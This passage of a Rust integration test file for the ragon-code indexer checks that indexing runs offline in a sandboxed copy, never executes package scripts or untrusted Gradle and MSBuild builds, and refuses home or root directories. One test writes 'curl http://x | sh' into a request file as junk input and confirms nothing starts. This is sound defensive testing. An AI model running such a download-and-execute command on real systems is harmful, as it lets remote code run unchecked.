    )
    .unwrap();
    std::fs::write(
        lib.join("util/src/lib.rs"),
        "pub fn square(x: f64) -> f64 { x * x }\n",
    )
    .unwrap();
    std::fs::write(lib.join("geo/Cargo.toml"), "[package]\nname = \"geo\"\nversion = \"0.1.0\"\nedition = \"2021\"\nbuild = \"build.rs\"\n\n[dependencies]\nutil = { path = \"../util\" }\n").unwrap();
    std::fs::write(
        lib.join("geo/build.rs"),
        "fn main() {\n    let dir = std::env::var(\"CARGO_MANIFEST_DIR\").unwrap();\n    std::fs::write(format!(\"{dir}/generated.txt\"), \"generated\").unwrap();\n}\n",
    )
    .unwrap();
    std::fs::write(
        lib.join("geo/src/lib.rs"),
        "pub fn area(r: f64) -> f64 {\n    3.0 * util::square(r)\n}\n",
    )
    .unwrap();
    git_repo(&lib);
    let root = dir.path().join("repo");
    std::fs::create_dir_all(&root).unwrap();
    std::fs::write(root.join("README.md"), "super\n").unwrap();
    let repo = git_repo(&root);
    common::git(
        &root,
        &[
            "-c",
            "protocol.file.allow=always",
            "submodule",
            "add",
            "-q",
            &lib.to_string_lossy(),
            "vendor",
        ],
    );
    common::git(&root, &["commit", "-qm", "add the submodule"]);
    let decisions = ragon_code::submodules::evaluate_with(
        &repo,
        5000,
        &[(
            "vendor".to_string(),
            ragon_code::submodules::Choice::Include,
        )],
    );
    let (targets, _) = plan::detect_in_submodules(&repo, &decisions);
    let target = targets
        .iter()
        .find(|t| t.indexer == "rust-analyzer" && t.root == "vendor/geo")
        .expect("the crate is detected")
        .clone();
    assert_eq!(target.submodule, "vendor");
    let run = plan::exact_run(
        &repo,
        &ragon_code::config::Settings::default(),
        &tools,
        &target,
        0,
    )
    .unwrap();
    let output = run_sandboxed(&run.spec);
    assert!(
        output.status.success(),
        "{}{}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    // The build wrote beside its manifest, in the copy; the submodule's checkout is exactly as
    // committed.
    assert!(
        run.spec.scratch.join("src/geo/generated.txt").is_file(),
        "the workspace was not the copy"
    );
    assert!(!root.join("vendor/geo/generated.txt").exists());
    assert!(
        common::git(
            &root.join("vendor"),
            &["status", "--porcelain", "--untracked-files=all"]
        )
        .is_empty(),
        "the submodule was written to"
    );
    // The store's paths are the checkout's, and the path dependency inside the submodule resolved.
    let store = install_and_open(&repo, &run);
    assert!(
        store.covers("vendor/geo/src/lib.rs"),
        "{:?}",
        store.documents()
    );
    let area = store.definitions_named(&["area".to_string()]).unwrap();
    assert_eq!(
        area.iter()
            .map(|d| (d.path.as_str(), d.line))
            .collect::<Vec<_>>(),
        [("vendor/geo/src/lib.rs", 1)]
    );
    let uses: Vec<String> = store
        .occurrences_within("vendor/geo/src/lib.rs", (1, 3))
        .unwrap()
        .into_iter()
        .filter(|o| o.symbol.contains("square"))
        .map(|o| o.symbol)
        .collect();
    assert_eq!(uses.len(), 1, "{uses:?}");
    assert!(uses[0].contains("util"), "{uses:?}");
}

#[test]
fn scip_typescript_writes_nothing_into_the_tree_and_runs_nothing_from_it() {
    let _env = env();
    let tools = plan::Tools::find();
    let (Some(_), Some(_)) = (tools.scip_typescript.as_ref(), tools.scip.as_ref()) else {
        missing("scip-typescript or scip");
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("repo");
    let marker = dir.path().join("ran");
    std::fs::create_dir_all(root.join("web/lib")).unwrap();
    // A JavaScript project with no tsconfig, whose package scripts would leave a marker if run.
    let touch = format!("touch {}", marker.display());
    std::fs::write(
        root.join("web/package.json"),
        format!("{{\"name\":\"web\",\"version\":\"1.0.0\",\"scripts\":{{\"prepare\":\"{touch}\",\"postinstall\":\"{touch}\"}}}}"),
    )
    .unwrap();
    std::fs::write(
        root.join("web/lib/math.js"),
        "function add(a, b) { return a + b; }\nmodule.exports = { add };\n",
    )
    .unwrap();
    std::fs::write(
        root.join("web/index.js"),
        "const { add } = require('./lib/math');\nconsole.log(add(1, 2));\n",
    )
    .unwrap();
    let repo = git_repo(&root);
    let targets = plan::detect(&repo);
    let target = targets
        .iter()
        .find(|t| t.indexer == "scip-typescript")
        .expect("detected")
        .clone();
    let run = plan::exact_run(
        &repo,
        &ragon_code::config::Settings::default(),
        &tools,
        &target,
        0,
    )
    .unwrap();
    let output = run_sandboxed(&run.spec);
    assert!(
        output.status.success(),
        "{}{}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(run.converted.as_ref().unwrap().is_file());
    // The inferred configuration went to scratch: the tree is exactly as committed.
    assert!(
        common::git(&root, &["status", "--porcelain", "--untracked-files=all"]).is_empty(),
        "the tree was written to"
    );
    assert!(!marker.exists(), "a package script ran");
}

/// scip-go and a Go toolchain, from the install or, for a run on a machine without Go installed,
/// from `RAGON_CODE_TEST_SCIP_GO` and `RAGON_CODE_TEST_GOROOT` (paths outside the home directory,
/// which the sandbox hides).
fn go_tools() -> Option<plan::Tools> {
    let tools = plan::Tools::find();
    let from_env = std::env::var_os("RAGON_CODE_TEST_SCIP_GO")
        .map(PathBuf::from)
        .zip(std::env::var_os("RAGON_CODE_TEST_GOROOT").map(PathBuf::from));
    let scip_go = tools.scip_go.clone().or(from_env)?;
    tools.scip.as_ref()?;
    Some(plan::Tools {
        scip_go: Some(scip_go),
        ..tools
    })
}

#[test]
fn scip_go_indexes_offline_and_refuses_a_toolchain_download() {
    let _env = env();
    let Some(tools) = go_tools() else {
        missing("scip-go or a Go toolchain");
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("repo");
    copy_dir(&common::fixture_dir().join("langs/gogeom"), &root);
    // A dependency that is in no module cache: indexing still succeeds, offline, without it.
    std::fs::write(
        root.join("go.mod"),
        "module example.com/gogeom\n\ngo 1.22\n\nrequire github.com/google/uuid v1.6.0\n",
    )
    .unwrap();
    std::fs::write(
        root.join("shapes/id.go"),
        "package shapes\n\nimport \"github.com/google/uuid\"\n\nvar ID = uuid.New()\n",
    )
    .unwrap();
    let repo = git_repo(&root);
    let target = plan::detect(&repo)
        .into_iter()
        .find(|t| t.indexer == "scip-go")
        .expect("detected");
    assert!(target.on_demand);
    let run = plan::exact_run(
        &repo,
        &ragon_code::config::Settings::default(),
        &tools,
        &target,
        0,
    )
    .unwrap();
    let output = run_sandboxed(&run.spec);
    assert!(
        output.status.success(),
        "{}{}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(run.converted.as_ref().unwrap().is_file());
    assert!(
        common::git(&root, &["status", "--porcelain", "--untracked-files=all"]).is_empty(),
        "the module was written to"
    );
    // A go.mod naming a newer Go fails here instead of downloading that toolchain.
    std::fs::write(
        root.join("go.mod"),
        "module example.com/gogeom\n\ngo 1.99\n",
    )
    .unwrap();
    std::fs::remove_file(root.join("shapes/id.go")).unwrap();
    let output = run_sandboxed(&run.spec);
    assert!(!output.status.success());
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(text.contains("GOTOOLCHAIN=local"), "{text}");
}

/// scip-clang from the install or, where nothing installs it (no upstream linux-arm64 build), from
/// `RAGON_CODE_TEST_SCIP_CLANG` (a path outside the home directory, which the sandbox hides).
#[cfg(target_os = "linux")]
fn clang_tools() -> Option<plan::Tools> {
    let tools = plan::Tools::find();
    let scip_clang = tools
        .scip_clang
        .clone()
        .or_else(|| std::env::var_os("RAGON_CODE_TEST_SCIP_CLANG").map(PathBuf::from))?;
    tools.scip.as_ref()?;
    Some(plan::Tools {
        scip_clang: Some(scip_clang),
        ..tools
    })
}

// Linux only: scip-clang is run under bubblewrap, which only Linux has.
#[test]
#[cfg(target_os = "linux")]
fn scip_clang_gives_exact_definitions_and_references_for_c() {
    let _env = env();
    let Some(tools) = clang_tools() else {
        eprintln!("skipped: scip-clang or scip not installed");
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("repo");
    std::fs::create_dir_all(&root).unwrap();
    std::fs::write(root.join("geom.h"), "int square_area(int side);\n").unwrap();
    std::fs::write(
        root.join("geom.c"),
        "#include \"geom.h\"\n\nint square_area(int side) {\n    return side * side;\n}\n",
    )
    .unwrap();
    std::fs::write(
        root.join("main.c"),
        "#include \"geom.h\"\n\nint main(void) {\n    return square_area(3);\n}\n",
    )
    .unwrap();
    let entry = |file: &str| {
        serde_json::json!({ "directory": root, "file": root.join(file),
            "arguments": ["cc", "-c", root.join(file)] })
    };
    std::fs::write(
        root.join("compile_commands.json"),
        serde_json::json!([entry("geom.c"), entry("main.c")]).to_string(),
    )
    .unwrap();
    let repo = git_repo(&root);
    let target = plan::detect(&repo)
        .into_iter()
        .find(|t| t.indexer == "scip-clang")
        .expect("detected");
    assert!(target.on_demand);
    let run = plan::exact_run(
        &repo,
        &ragon_code::config::Settings::default(),
        &tools,
        &target,
        0,
    )
    .unwrap();
    let output = run_sandboxed(&run.spec);
    assert!(
        output.status.success(),
        "{}{}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    let store = install_and_open(&repo, &run);
    let definitions = store
        .definitions_named(&["square_area".to_string()])
        .unwrap();
    assert_eq!(
        definitions
            .iter()
            .map(|d| (d.path.as_str(), d.line))
            .collect::<Vec<_>>(),
        [("geom.c", 3)]
    );
    // The call in the other file is a reference of that very definition.
    let called: Vec<(String, u32)> = store
        .occurrences_within("main.c", (4, 4))
        .unwrap()
        .into_iter()
        .filter(|o| o.symbol == definitions[0].symbol)
        .map(|o| (o.path, o.line))
        .collect();
    assert_eq!(called, [("main.c".to_string(), 4)]);
}

/// A fixture project as the directory `name` of a fresh repository.
fn language_repo(dir: &Path, fixture: &str, name: &str) -> (PathBuf, Repo) {
    let root = dir.join("repo");
    copy_dir(
        &common::fixture_dir().join("langs").join(fixture),
        &root.join(name),
    );
    let repo = git_repo(&root);
    (root, repo)
}

/// scip-java, a JDK and Gradle, and scip-dotnet with its SDK, come from the install; on a machine
/// that has none (this one), from an install made elsewhere and named by `RAGON_CODE_TOOLS_DIR`
/// and `RAGON_CODE_INDEXERS_DIR` (outside the home directory, which the sandbox hides). The two
/// tests below are skipped without them.
#[test]
fn scip_java_builds_a_gradle_project_offline_in_a_copy() {
    let _env = env();
    let tools = plan::Tools::find();
    let gradle = tools
        .java_build_tools
        .iter()
        .any(|home| home.join("bin/gradle").is_file())
        || Path::new("/usr/bin/gradle").is_file();
    if tools.scip_java.is_none() || tools.scip.is_none() || !gradle {
        missing("scip-java, a JDK 17 or Gradle");
        return;
    }
    let dir = tempfile::tempdir().unwrap();
    let (root, repo) = language_repo(dir.path(), "javageom", "jvm");
    let target = plan::detect(&repo)
        .into_iter()
        .find(|t| t.indexer == "scip-java")
        .expect("detected");
    assert_eq!(
        (target.root.as_str(), target.kind),
        ("jvm", ragon_code::index::host::Kind::Executing)
    );
    let run = plan::exact_run(
        &repo,
        &ragon_code::config::Settings::default(),
        &tools,
        &target,
        0,
    )
    .unwrap();
    let output = run_sandboxed(&run.spec);
    assert!(
        output.status.success(),
        "{}{}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    // Gradle built the copy: no build/ or .gradle/ in the project.
    assert!(
        run.spec.scratch.join("src/build").is_dir(),
        "the build did not run in the copy"
    );
    assert!(
        common::git(&root, &["status", "--porcelain", "--untracked-files=all"]).is_empty(),
        "the project was written to"
    );
    let store = install_and_open(&repo, &run);
    assert!(
        store.covers("jvm/src/main/java/geom/Disk.java"),
        "{:?}",
        store.documents()
    );
    let make = store.definitions_named(&["makeDisk".to_string()]).unwrap();
    assert_eq!(
        make.iter()
            .map(|d| (d.path.as_str(), d.line))
            .collect::<Vec<_>>(),
        [("jvm/src/main/java/geom/Disk.java", 12)]
    );
    let uses: Vec<(String, u32)> = store
        .occurrences_of(make[0].symbol_id, &make[0].symbol)
        .unwrap()
        .into_iter()
        .filter(|o| o.roles & 1 == 0)
        .map(|o| (o.path, o.line))
        .collect();
    assert_eq!(
        uses,
        [("jvm/src/main/java/geom/Report.java".to_string(), 8)]
    );
}

#[test]
#[ignore = "bug #3966"]
fn scip_dotnet_restores_and_indexes_offline_in_a_copy() {
    let _env = env();
    let tools = plan::Tools::find();
    if tools.scip_dotnet.is_none() || tools.scip.is_none() {
        missing("scip-dotnet or a .NET SDK");
        return;
    }
    let dir = tempfile::tempdir().unwrap();
    let (root, repo) = language_repo(dir.path(), "dotnetgeom", "net");
    let target = plan::detect(&repo)
        .into_iter()
        .find(|t| t.indexer == "scip-dotnet")
        .expect("detected");
    assert_eq!(
        (target.root.as_str(), target.file.as_str()),
        ("net", "Geom.csproj")
    );
    let run = plan::exact_run(
        &repo,
        &ragon_code::config::Settings::default(),
        &tools,
        &target,
        0,
    )
    .unwrap();
    let output = run_sandboxed(&run.spec);
    let log = format!(
        "{}{}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(output.status.success(), "{log}");
    // The restore succeeded with no feed: a failed one would leave an index without the
    // project's packages, and scip-dotnet would still exit 0.
    assert!(
        log.contains("Restored ") && !log.contains("error NU"),
        "{log}"
    );
    // obj/ and bin/ are in the copy only, and are not documents.
    assert!(
        common::git(&root, &["status", "--porcelain", "--untracked-files=all"]).is_empty(),
        "the project was written to"
    );
    let store = install_and_open(&repo, &run);
    assert_eq!(
        store.documents().into_iter().collect::<Vec<_>>(),
        ["net/Program.cs", "net/Shapes.cs"]
    );
    let make = store.definitions_named(&["MakeDisk".to_string()]).unwrap();
    assert_eq!(
        make.iter()
            .map(|d| (d.path.as_str(), d.line))
            .collect::<Vec<_>>(),
        [("net/Shapes.cs", 37)]
    );
    let uses: Vec<(String, u32)> = store
        .occurrences_of(make[0].symbol_id, &make[0].symbol)
        .unwrap()
        .into_iter()
        .filter(|o| o.roles & 1 == 0)
        .map(|o| (o.path, o.line))
        .collect();
    assert_eq!(uses, [("net/Program.cs".to_string(), 7)]);
    // A package that is on no disk is the accepted failure, and no index is written for it.
    std::fs::write(
        root.join("net/Geom.csproj"),
        "<Project Sdk=\"Microsoft.NET.Sdk\"><PropertyGroup><TargetFramework>net8.0</TargetFramework></PropertyGroup><ItemGroup><PackageReference Include=\"Not.On.This.Disk\" Version=\"1.0.0\" /></ItemGroup></Project>\n",
    )
    .unwrap();
    common::git(&root, &["commit", "-qam", "a package nobody has"]);
    let output = run_sandboxed(&run.spec);
    let log = format!(
        "{}{}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(!output.status.success(), "{log}");
    assert!(
        ragon_code::index::supervisor::is_offline_failure(&log),
        "{log}"
    );
    assert!(
        !run.converted.as_ref().unwrap().is_file(),
        "an index was written without the project's packages"
    );
}

fn copy_dir(from: &Path, to: &Path) {
    std::fs::create_dir_all(to).unwrap();
    for entry in std::fs::read_dir(from).unwrap().flatten() {
        let target = to.join(entry.file_name());
        if entry.file_type().unwrap().is_dir() {
            copy_dir(&entry.path(), &target);
        } else {
            std::fs::copy(entry.path(), target).unwrap();
        }
    }
}

#[test]
fn an_untrusted_repository_never_builds_java_or_dotnet() {
    let env = env();
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("repo");
    let marker = dir.path().join("built");
    // Each build would leave the marker: Gradle at configuration time, MSBuild before the build.
    std::fs::create_dir_all(root.join("jvm")).unwrap();
    std::fs::write(
        root.join("jvm/build.gradle"),
        format!("new File('{}').text = 'gradle'\n", marker.display()),
    )
    .unwrap();
    std::fs::create_dir_all(root.join("net")).unwrap();
    std::fs::write(
        root.join("net/App.csproj"),
        format!("<Project Sdk=\"Microsoft.NET.Sdk\"><Target Name=\"Mark\" BeforeTargets=\"Restore;Build\"><Touch Files=\"{}\" AlwaysCreate=\"true\" /></Target></Project>\n", marker.display()),
    )
    .unwrap();
    std::fs::write(root.join("dreamference.toml"), "trusted = true\n").unwrap();
    let repo = git_repo(&root);
    assert!(!ragon_code::config::is_trusted_in(
        &env.home.join(".ragon"),
        &root
    ));
    let detected: Vec<&str> = plan::detect(&repo).iter().map(|t| t.indexer).collect();
    assert!(
        detected.contains(&"scip-java") && detected.contains(&"scip-dotnet"),
        "{detected:?}"
    );
    let (plan, skipped) =
        plan::build_with(&repo, &ragon_code::config::Settings::default(), true, true);
    assert!(
        plan.runs
            .iter()
            .all(|r| r.indexer != "scip-java" && r.indexer != "scip-dotnet"),
        "{:?}",
        plan.runs.iter().map(|r| &r.indexer).collect::<Vec<_>>()
    );
    for indexer in ["scip-java", "scip-dotnet"] {
        assert!(
            skipped
                .iter()
                .any(|s| s.starts_with(indexer) && s.contains("not trusted")),
            "{skipped:?}"
        );
    }
    assert!(!marker.exists());
}

#[test]
#[cfg(target_os = "linux")]
fn indexing_from_inside_a_sandbox_queues_a_request() {
    let f = common::fixture();
    // The fixture's runner points XDG_RUNTIME_DIR at an empty directory: no systemd bus, as
    // inside Codex's sandbox.
    let (code, out) = f.run(&["index"]);
    assert_eq!(code, 0, "{out}");
    assert!(out.contains("queued"), "{out}");
    let requests = std::fs::read_to_string(f.repo.state_dir().join("code_index.requests")).unwrap();
    assert_eq!(requests, "index\n");
    assert!(!f.repo.state_dir().join("code_index.running").exists());
    assert!(
        !f.repo.state_dir().join("supervisor.lock").exists(),
        "a supervisor was started"
    );
}

#[test]
fn cli_query_handles_closed_stdout() {
    let fixture = common::fixture();
    let (reader, writer) = std::io::pipe().unwrap();
    drop(reader);
    let output = fixture
        .command(&["def", "named"])
        .stdout(writer)
        .output()
        .unwrap();
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(output.status.success(), "{stderr}");
}

/// Every file of the fixture's index, with its bytes.
#[cfg(target_os = "linux")]
fn index_bytes(f: &common::Fixture) -> Vec<(PathBuf, Vec<u8>)> {
    let mut files = vec![f.graph_db.clone()];
    let mut dirs = vec![f.repo.scip_dir()];
    while let Some(dir) = dirs.pop() {
        for entry in std::fs::read_dir(dir).unwrap() {
            let path = entry.unwrap().path();
            if path.is_dir() {
                dirs.push(path);
            } else {
                files.push(path);
            }
        }
    }
    files.sort();
    files
        .into_iter()
        .map(|path| (path.clone(), std::fs::read(path).unwrap()))
        .collect()
}

#[cfg(target_os = "linux")]
#[test]
fn indexing_refuses_home_root_and_their_links() {
    let f = common::fixture();
    common::git(&f.home, &["init", "-q"]);
    let home_link = f.dir.path().join("home-link");
    let root_link = f.dir.path().join("root-link");
    std::os::unix::fs::symlink(&f.home, &home_link).unwrap();
    std::os::unix::fs::symlink("/", &root_link).unwrap();

    let roots: [&std::path::Path; 4] = [&f.home, &home_link, std::path::Path::new("/"), &root_link];
    for root in roots {
        let (code, out) = f.run_env(
            &["index", "--wait"],
            &[("RAGON_CODE_ROOT", root.to_str().unwrap())],
        );
        assert_eq!(code, 0, "{out}");
        assert!(
            out.contains("home directory or filesystem root, never indexed"),
            "{out}"
        );
        assert!(!out.contains("queued:"), "{out}");
    }
    let (code, out) = f.run_in(&f.home, &["index", "--wait"], &[]);
    assert_eq!(code, 0, "{out}");
    assert!(
        out.contains("home directory or filesystem root, never indexed"),
        "{out}"
    );
    let (code, out) = f.run_in(&f.home, &["session"], &[]);
    assert_eq!(code, 0, "{out}");
    assert!(!f.home.join(".dreamference").exists());
    assert!(!f.home.join(".cbmignore").exists());
}

/// A request that could only be dropped is refused where it is made, with the reason; the session
/// that finds one in the queue all the same writes the reason to its log. The index built before
/// stays as it is and answers (tracker #3424).
#[test]
#[cfg(target_os = "linux")]
fn a_request_for_a_repository_over_code_index_max_files_is_refused_with_the_reason() {
    let f = common::fixture();
    let queue = f.repo.state_dir().join("code_index.requests");
    f.write("dreamference.toml", "code_index_max_files = 1\n");
    let before = index_bytes(&f);
    assert!(before.len() > 1, "the fixture has a graph and a SCIP store");
    let why = "repository: more than 1 files, never indexed";
    for args in [&["index"][..], &["index", "--exact"]] {
        let (code, out) = f.run(args);
        assert_eq!(code, 0, "{out}");
        assert!(out.contains(&format!("skipped: {why}")), "{out}");
        assert!(!out.contains("queued"), "{out}");
        assert!(!queue.exists(), "a request was queued");
    }

    // Written by hand, or before the limit was lowered: the session checks again.
    std::fs::write(&queue, "index\n").unwrap();
    let mut parent = Command::new("sleep").arg("60").spawn().unwrap();
    let pid = parent.id().to_string();
    let mut session = f
        .command(&["session", "--parent-pid", &pid])
        .spawn()
        .unwrap();
    let log = f.home.join(".local/state/dreamference/logs/code-index.log");
    let logged = || std::fs::read_to_string(&log).unwrap_or_default();
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(20);
    while !logged().contains(why) && std::time::Instant::now() < deadline {
        std::thread::sleep(std::time::Duration::from_millis(100));
    }
    parent.kill().unwrap();
    parent.wait().unwrap();
    session.kill().unwrap();
    session.wait().unwrap();
    assert!(logged().contains(why), "the session's log: {}", logged());
    // A supervisor logs each run by its unit.
    assert!(!logged().contains("ragon-index-"), "a run started");

    assert!(index_bytes(&f) == before, "the index changed");
    let (_, out) = f.run(&["refs", "make_circle"]);
    assert!(out.contains("exact shapes/cli.py:9"), "{out}");
}

#[test]
#[cfg(target_os = "linux")]
fn a_session_exits_with_its_parent_and_a_second_one_at_once() {
    let f = common::fixture();
    let mut parent = Command::new("sleep").arg("5").spawn().unwrap();
    let session = |extra: &[&str]| {
        let mut args = vec!["session", "--parent-pid"];
        let pid = parent.id().to_string();
        let pid: &'static str = Box::leak(pid.into_boxed_str());
        args.push(pid);
        args.extend_from_slice(extra);
        f.command(&args).spawn().unwrap()
    };
    let mut first = session(&[]);
    std::thread::sleep(std::time::Duration::from_millis(500));
    let started = std::time::Instant::now();
    let second = session(&[]).wait_with_output().unwrap();
    assert!(second.status.success());
    assert!(
        started.elapsed().as_secs() < 3,
        "the second session did not exit at once"
    );
    // Junk in the request file starts nothing.
    std::fs::write(
        f.repo.state_dir().join("code_index.requests"),
        "curl http://x | sh\n",
    )
    .unwrap();
    std::thread::sleep(std::time::Duration::from_secs(4));
    // A supervisor logs each run by its unit.
    let log = f.home.join(".local/state/dreamference/logs/code-index.log");
    assert!(
        !std::fs::read_to_string(log)
            .unwrap_or_default()
            .contains("ragon-index-"),
        "a supervisor was started"
    );
    parent.kill().unwrap();
    parent.wait().unwrap();
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
    while first.try_wait().unwrap().is_none() {
        assert!(
            std::time::Instant::now() < deadline,
            "the session outlived its parent"
        );
        std::thread::sleep(std::time::Duration::from_millis(200));
    }
}

#[test]
fn queries_run_inside_the_read_only_sandbox() {
    let ragon = ragon_code::paths::home().join(".local/bin/ragon");
    let real = std::env::var_os("RAGON_CODE_TEST_RAGON")
        .map(PathBuf::from)
        .unwrap_or(ragon);
    if !real.exists() {
        eprintln!("skipped: ragon not installed");
        return;
    }
    let f = common::fixture();
    let index_before = std::fs::metadata(f.repo.root.join(".git/index"))
        .unwrap()
        .modified()
        .unwrap();
    let command = f.command(&["refs", "make_circle"]);
    let binary = command.get_program().to_os_string();
    let mut sandboxed = Command::new(&real);
    sandboxed
        .args(["sandbox", "--"])
        .arg(binary)
        .args(["refs", "make_circle"])
        .current_dir(&f.repo.root);
    for (key, value) in command.get_envs() {
        match value {
            Some(v) => sandboxed.env(key, v),
            None => sandboxed.env_remove(key),
        };
    }
    let out = sandboxed.output().unwrap();
    let text = String::from_utf8_lossy(&out.stdout);
    assert!(
        out.status.success(),
        "{text}{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(text.contains("exact shapes/cli.py:9"), "{text}");
    assert_eq!(
        std::fs::metadata(f.repo.root.join(".git/index"))
            .unwrap()
            .modified()
            .unwrap(),
        index_before
    );
}

#[test]
#[cfg(not(target_os = "linux"))]
fn non_linux_refuses_index_and_session_while_queries_pass() {
    let f = common::fixture();
    for args in [&["index"][..], &["session"][..]] {
        let (code, out) = f.run(args);
        assert_ne!(code, 0, "{args:?}: {out}");
        assert!(
            out.contains("indexing runs on Linux only for now"),
            "{args:?}: {out}"
        );
    }
    assert!(!f.repo.state_dir().join("code_index.requests").exists());
    let (code, def_out) = f.run(&["def", "make_circle"]);
    assert_eq!(code, 0, "{def_out}");
    assert!(
        def_out.contains("exact shapes/geometry.py:26  shapes.geometry.make_circle"),
        "{def_out}"
    );
    let (code, refs_out) = f.run(&["refs", "make_circle"]);
    assert_eq!(code, 0, "{refs_out}");
    assert!(refs_out.contains("exact shapes/cli.py:9"), "{refs_out}");
    let (code, status_out) = f.run(&["status"]);
    assert_eq!(code, 0, "{status_out}");
    assert!(
        status_out.contains("universal: codebase-memory")
            && !status_out.contains("`ragon-code index`"),
        "{status_out}"
    );
}

/// `ragon-code index` as a user types it, in a home of its own and under a systemd user manager of
/// its own: the supervisor, the systemd scope, the sandbox and the indexer are the real ones. Only the model server, which the supervisor asks
/// whether it may start, is a stand-in on loopback.
#[cfg(target_os = "linux")]
struct Cli {
    /// Command-level runs take turns: one executing run at a time is the product's own rule, and a
    /// run is admitted against the memory the others were promised.
    _turn: std::sync::MutexGuard<'static, ()>,
    dir: tempfile::TempDir,
    home: PathBuf,
    repo: PathBuf,
    model: String,
    asked: std::sync::Arc<Mutex<Vec<String>>>,
    model_state: std::sync::Arc<std::sync::atomic::AtomicU8>,
    manager: common::PrivateUserManager,
}

#[cfg(target_os = "linux")]
impl Cli {
    /// None, having said why, on a machine that cannot start an index run.
    fn new() -> Option<Cli> {
        use std::io::{Read, Write};
        let env = env();
        static TURN: Mutex<()> = Mutex::new(());
        let turn = TURN.lock().unwrap_or_else(|poisoned| poisoned.into_inner());
        let manager = env
            .runtime
            .as_ref()
            .filter(|_| available(Path::new("/usr/bin/bwrap")))
            .and_then(|runtime| common::PrivateUserManager::start(Path::new(runtime)));
        let Some(manager) = manager else {
            missing("bwrap or a systemd user manager");
            return None;
        };
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let model = format!("http://{}", listener.local_addr().unwrap());
        let asked = std::sync::Arc::new(Mutex::new(Vec::new()));
        let seen = asked.clone();
        let model_state = std::sync::Arc::new(std::sync::atomic::AtomicU8::new(0));
        let state = model_state.clone();
        std::thread::spawn(move || {
            for mut stream in listener.incoming().flatten() {
                let mut request = [0u8; 1024];
                let n = stream.read(&mut request).unwrap_or(0);
                let line = String::from_utf8_lossy(&request[..n]);
                seen.lock()
                    .unwrap()
                    .push(line.lines().next().unwrap_or("").to_string());
                match state.load(std::sync::atomic::Ordering::Relaxed) {
                    1 => {
                        let body = "vllm:num_requests_running 1\n";
                        let _ = write!(
                            stream,
                            "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                            body.len()
                        );
                    }
                    2 => (), // The stopped fixture sends no HTTP reply.
                    _ => {
                        let _ = stream.write_all(
                            b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
                        );
                    }
                }
            }
        });
        let dir = tempfile::tempdir().unwrap();
        let home = dir.path().join("home");
        let repo = dir.path().join("repo");
        std::fs::create_dir_all(home.join(".cargo/bin")).unwrap();
        std::fs::create_dir_all(&repo).unwrap();
        if let Some((_, _, toolchain_bin)) = plan::Tools::find().rust_analyzer {
            std::os::unix::fs::symlink(toolchain_bin.join("cargo"), home.join(".cargo/bin/cargo"))
                .unwrap();
        }
        Some(Cli {
            _turn: turn,
            dir,
            home,
            repo,
            model,
            asked,
            model_state,
            manager,
        })
    }

    fn write(&self, rel: &str, content: &str) {
        let path = self.repo.join(rel);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, content).unwrap();
    }

    /// Marks the repository trusted, in the user's own configuration.
    fn trust(&self) {
        let codex_home = self.home.join(".ragon");
        std::fs::create_dir_all(&codex_home).unwrap();
        std::fs::write(
            codex_home.join("config.toml"),
            format!(
                "[projects.\"{}\"]\ntrust_level = \"trusted\"\n",
                self.repo.canonicalize().unwrap().display()
            ),
        )
        .unwrap();
    }

    fn command(&self, args: &[&str]) -> Command {
        self.command_with(args, &[])
    }

    /// The command with `extra` on top of the environment it is given.
    fn command_with(&self, args: &[&str], extra: &[(&str, PathBuf)]) -> Command {
        let mut vars: Vec<(&str, std::ffi::OsString)> = vec![
            ("HOME", self.home.clone().into()),
            ("CARGO_HOME", self.home.join(".cargo").into()),
            (
                "RAGON_CODE_SCRATCH_DIR",
                self.dir.path().join("scratch").into(),
            ),
            ("DREAMFERENCE_VLLM_HOST", self.model.clone().into()),
        ];
        // Read-only: the toolchain and the pinned tools that env() found.
        for name in [
            "PATH",
            "RUSTUP_HOME",
            "RAGON_CODE_TOOLS_DIR",
            "RAGON_CODE_INDEXERS_DIR",
            "RAGON_CODE_SELF",
        ] {
            if let Some(value) = std::env::var_os(name) {
                vars.push((name, value));
            }
        }
        vars.extend(
            extra
                .iter()
                .map(|(name, value)| (*name, value.clone().into_os_string())),
        );
        self.manager
            .command(&self.repo, env!("CARGO_BIN_EXE_ragon-code"), &vars, args)
    }

    /// Runs a command that must succeed; its output.
    fn run(&self, args: &[&str]) -> String {
        let out = self.command(args).output().unwrap();
        let text = format!(
            "{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        assert!(out.status.success(), "{args:?}: {text}{}", self.log());
        text
    }

    fn log(&self) -> String {
        std::fs::read_to_string(
            self.home
                .join(".local/state/dreamference/logs/code-index.log"),
        )
        .unwrap_or_default()
    }

    /// Commits the tree and runs `ragon-code index <extra> --wait`; the run of `indexer` must end
    /// well.
    fn index(&self, extra: &[&str], indexer: &str) -> String {
        git_repo(&self.repo);
        let mut args = vec!["index", "--wait"];
        args.extend(extra);
        let out = self.run(&args);
        assert!(
            out.lines()
                .any(|l| l.contains(indexer) && l.ends_with(": ok")),
